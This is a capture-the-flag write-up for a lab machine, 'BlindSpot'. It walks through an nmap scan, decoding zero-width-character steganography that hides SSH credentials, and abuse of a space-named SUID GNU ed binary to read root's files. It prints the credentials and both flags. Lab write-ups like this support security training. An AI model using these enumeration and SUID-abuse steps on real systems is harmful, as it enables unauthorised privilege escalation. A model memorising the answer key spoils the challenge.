# BlindSpot — CTF Writeup

**Difficulty:** Easy  
**Flags:** 2 (user + root)

---

## Reconnaissance

```bash
nmap -sV -sC -p 80 -T4 --min-rate 5000 192.168.56.109
```

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.14.3)
```

Only one open port — HTTP on 80.

---

## User Flag

### Zero-Width Character Steganography

```bash
curl -s http://192.168.56.109/
# Flag is not here  <-- looks empty, but...

curl -s http://192.168.56.109/ | cat -v
# Flag is not hereM-bM-^@M-^KM-bM-^@M-^MM-bM-^@M-^M...
```

After the visible text "Flag is not here" there are hidden invisible Unicode characters:

| Character | Hex | cat -v | Bit |
|-----------|-----|--------|-----|
| Zero Width Space | U+200B | `M-bM-^@M-^K` | `0` |
| Zero Width Joiner | U+200D | `M-bM-^@M-^M` | `1` |

The two characters encode a binary stream. Splitting into 8-bit chunks and converting to ASCII:

```python
raw = "M-bM-^@M-^KM-bM-^@M-^M..."  # cat -v output

bits = raw.replace("M-bM-^@M-^K", "0").replace("M-bM-^@M-^M", "1")

result = ""
for i in range(0, len(bits) - len(bits) % 8, 8):
    result += chr(int(bits[i:i+8], 2))

print(result)  # flag{1nv151b13:invisible}
```

**The flag contains credentials:** `1nv151b13` : `invisible`

```bash
ssh 1nv151b13@192.168.56.109
# password: invisible
```

```
flag{user-1f1ae47bd96611161d31fc093e6100ac}
```

---

## Root Flag

### SUID Enumeration

```bash
find / -perm -4000 2>/dev/null
```

```
/bin/bbsuid          <-- non-standard custom binary
/usr/bin/            <-- binary named with a space!
/usr/bin/sudo
...
```

### /usr/bin/ — SUID GNU ed

The entry `/usr/bin/ ` is not a directory listing — it's a file whose name is a single space character. Easy to miss in `find` output since it blends into the path.

```bash
ls -la "/usr/bin/ "
# ---s--x--x  1 root root  (GNU ed)

strings "/usr/bin/ "
# GNU ed is a line-oriented text editor...
```

`ed` supports shell command execution via `!` and arbitrary file reads. When run with the SUID bit set, it operates with root privileges.

### GTFOBins: ed → Arbitrary File Read

```bash
"/usr/bin/ "
```

Inside ed:
```
r /root/root.txt
,p
```

```
flag{root-8083a5afb210d1ec3384979780320c1b}
```

---

## Flags

| | Flag |
|-|------|
| **User** | `flag{user-1f1ae47bd96611161d31fc093e6100ac}` |
| **Root** | `flag{root-8083a5afb210d1ec3384979780320c1b}` |

---

## Summary

| Step | Technique |
|------|-----------|
| Enumeration | Nmap, curl |
| Initial Foothold | Zero-Width Character steganography (U+200B/U+200D binary encoding) |
| Privilege Escalation | SUID `ed` with a space-named binary → arbitrary file read ([GTFOBins](https://gtfobins.github.io/gtfobins/ed/)) |

**Key trick:** the binary's name is ` ` (a single space), which makes it invisible in `find` output — it blends perfectly into `/usr/bin/ `.